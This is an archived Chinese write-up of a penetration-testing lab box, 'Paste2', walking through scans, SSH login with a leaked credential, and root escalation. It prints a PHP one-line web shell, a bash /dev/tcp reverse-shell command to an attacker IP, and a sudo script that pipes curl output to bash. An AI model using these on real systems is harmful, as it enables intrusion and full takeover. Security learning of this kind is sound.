---
title: Paste2[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Paste2
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 通过信息收集和目录扫描发现隐藏目录及pastebin泄露的SSH凭证，登录后利用sudo提权结合一句话木马和反弹shell获取root权限。
license: 版权归原作者所有
content_hash: sha256:df54dd16ee6af676bd32a1cd237e92d2f11522ab6ff87e2eff604c4383793d04
---

> **原文标题**：Paste2[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Paste2>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.5.128   08:00:27:0c:e8:71       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.5.128
7
```

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-29 05:43 EDT
4Nmap scan report for Paste2.lan (192.168.5.128)
5Host is up (0.0018s latency).
6Not shown: 998 closed tcp ports (reset)
7PORT   STATE SERVICE VERSION
822/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp open  http    Apache httpd 2.4.62 ((Debian))
14|_http-title: Site doesn't have a title (text/html).
15|_http-server-header: Apache/2.4.62 (Debian)
16MAC Address: 08:00:27:0C:E8:71 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
17Device type: general purpose|router
18Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
19OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
20OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
21Network Distance: 1 hop
22Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
23
24TRACEROUTE
25HOP RTT     ADDRESS
261   1.85 ms Paste2.lan (192.168.5.128)
27
28OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
29Nmap done: 1 IP address (1 host up) scanned in 8.37 seconds
```

# 目录扫描

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.5.128
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              gz,txt,tar,shtml,php,php3,html,bk,bak,zip
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.html                (Status: 403) [Size: 278]
19/index.html           (Status: 200) [Size: 36]
20/.php                 (Status: 403) [Size: 278]
21/4567                 (Status: 301) [Size: 313] [--> http://192.168.5.128/4567/]
22/.php                 (Status: 403) [Size: 278]
23/.html                (Status: 403) [Size: 278]
24/0596004567_bkt       (Status: 301) [Size: 323] [--> http://192.168.5.128/0596004567_bkt/]
25/server-status        (Status: 403) [Size: 278]
26Progress: 2426160 / 2426171 (100.00%)
27===============================================================
28Finished
29===============================================================
```

扫出来两个目录，接着扫

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP/4567 -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.5.128/4567
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              php,php3,txt,zip,tar,gz,shtml,html,bk,bak
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.html                (Status: 403) [Size: 278]
19/index.html           (Status: 200) [Size: 31]
20/.php                 (Status: 403) [Size: 278]
21/.php                 (Status: 403) [Size: 278]
22/.html                (Status: 403) [Size: 278]
23Progress: 2426160 / 2426171 (100.00%)
24===============================================================
25Finished
26===============================================================
27
28┌──(root㉿kali)-[~]
29└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP/0596004567_bkt -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
30===============================================================
31Gobuster v3.6
32by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
33===============================================================
34[+] Url:                     http://192.168.5.128/0596004567_bkt
35[+] Method:                  GET
36[+] Threads:                 10
37[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
38[+] Negative Status codes:   404
39[+] User Agent:              gobuster/3.6
40[+] Extensions:              tar,gz,shtml,php,html,php3,txt,bk,bak,zip
41[+] Timeout:                 10s
42===============================================================
43Starting gobuster in directory enumeration mode
44===============================================================
45/.php                 (Status: 403) [Size: 278]
46/.html                (Status: 403) [Size: 278]
47/index.php            (Status: 500) [Size: 0]
48/.php                 (Status: 403) [Size: 278]
49/.html                (Status: 403) [Size: 278]
50Progress: 2426160 / 2426171 (100.00%)
51===============================================================
52Finished
53===============================================================
```

啥也没扫出来，挨个看看

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl -s $IP
3<h1>Paste it</h1>
4<!-- D9WjiAks -->
5
6┌──(root㉿kali)-[~]
7└─# curl -s $IP/4567/
8<!-- https://pastebin.com/ -->
9
10┌──(root㉿kali)-[~]
11└─# curl -s $IP/0596004567_bkt/
12
```

不难猜到要访问 <https://pastebin.com/D9WjiAks>

在剪贴板得到 `yi:0c2707999a`，80 端口没东西了，又开着 22 端口，大概率是 ssh 的账密

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ssh yi@$IP
3yi@192.168.5.128's password:
4Linux Paste2 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
5
6The programs included with the Debian GNU/Linux system are free software;
7the exact distribution terms for each program are described in the
8individual files in /usr/share/doc/*/copyright.
9
10Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
11permitted by applicable law.
12Last login: Mon Sep 29 07:04:21 2025 from 192.168.5.153
13yi@Paste2:~$ id
14uid=1000(yi) gid=1000(yi) groups=1000(yi)
```

在隔壁目录拿到 `/home/slash` 拿到 flag

cmd

```cmd
1yi@Paste2:/home/slash$ cat user.txt
2flag{user-0c2707999aaeaf86ae88992ccb47ef81}
```

# 提权

列出当前用户允许通过 sudo 执行的命令

cmd

```cmd
1yi@Paste2:~$ sudo -l
2Matching Defaults entries for yi on Paste2:
3    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
4
5User yi may run the following commands on Paste2:
6    (ALL) NOPASSWD: /opt/back.sh
7yi@Paste2:~$ cat /opt/back.sh
8#!/bin/bash
9curl  -s  http://localhost/404.html | bash
```

看了下只有 `www-data` 组的用户有权限

cmd

```cmd
1yi@Paste2:~$ ls -ld /var/www/html
2drwxr-xr-x 4 www-data www-data 4096 Sep 28 06:27 /var/www/html
```

接下来看看前面扫出来的 `0596004567_bkt/index.php`

cmd

```cmd
1yi@Paste2:~$ cd /var/www/html/0596004567_bkt/
2yi@Paste2:/var/www/html/0596004567_bkt$ ls -la
3total 12
4drwxr-xr-x 2 www-data www-data 4096 Sep 28 06:28 .
5drwxr-xr-x 4 www-data www-data 4096 Sep 28 06:27 ..
6-rw-r--r-- 1 www-data www-data   27 Sep 28 06:28 index.php
7yi@Paste2:/var/www/html/0596004567_bkt$ cat index.php
8<?php system($_GET[0]); ?>
```

一句话木马，利用它写一个反弹 shell

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl "http://$IP/0596004567_bkt/index.php?0=echo%20%27bash%20-i%20%3E%26%20/dev/tcp/192.168.5.153/4444%200%3E%261%27%20%3E%20/var/www/html/404.html"
```

回靶机看看写进去没

cmd

```cmd
1yi@Paste2:/var/www/html/0596004567_bkt$ cat /var/www/html/404.html
2bash -i >& /dev/tcp/192.168.5.153/4444 0>&1
```

在攻击机监听

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nc -lnvp 4444
```

回到靶机用 sudo 运行 `/opt/back.sh`

cmd

```cmd
1yi@Paste2:/var/www/html/0596004567_bkt$ sudo /opt/back.sh
```

回到攻击机拿到 root shell

cmd

```cmd
1root@Paste2:~# cat /root/root.txt
2cat /root/root.txt
3flag{root-710cab02d94f609e4ca3c981bd8ade38}
```
